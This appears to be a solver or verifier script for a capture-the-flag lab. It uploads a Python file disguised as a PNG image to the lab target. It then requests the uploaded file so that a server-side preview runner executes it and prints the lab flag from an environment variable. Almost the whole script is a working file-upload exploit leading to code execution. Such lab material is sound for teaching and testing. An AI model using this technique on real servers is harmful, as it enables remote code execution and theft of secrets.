"""Upload a Python payload disguised as image/png, then trigger the preview runner."""

from __future__ import annotations

import re
import sys
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def extract_flag() -> str:
    boundary = "----LksLabBoundary7f3a"
    payload = b'import os\nprint(os.environ.get("LAB_FLAG", ""))\n'
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="file"; filename="preview.py"\r\n'
        "Content-Type: image/png\r\n\r\n"
    ).encode("utf-8") + payload + f"\r\n--{boundary}--\r\n".encode("utf-8")
    upload = urllib.request.Request(
        f"{TARGET}/upload",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    upload_response = urllib.request.urlopen(upload, timeout=8).read().decode("utf-8", "replace")
    if "/uploads/preview.py" not in upload_response:
        raise ValueError("Upload tidak diterima atau nama file berubah.")

    output = urllib.request.urlopen(f"{TARGET}/uploads/preview.py", timeout=8).read().decode("utf-8", "replace")
    match = re.search(r"LKS\{[^}]+\}", output)
    if not match:
        raise ValueError("Flag tidak ditemukan pada output pratinjau.")
    return match.group(0)


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
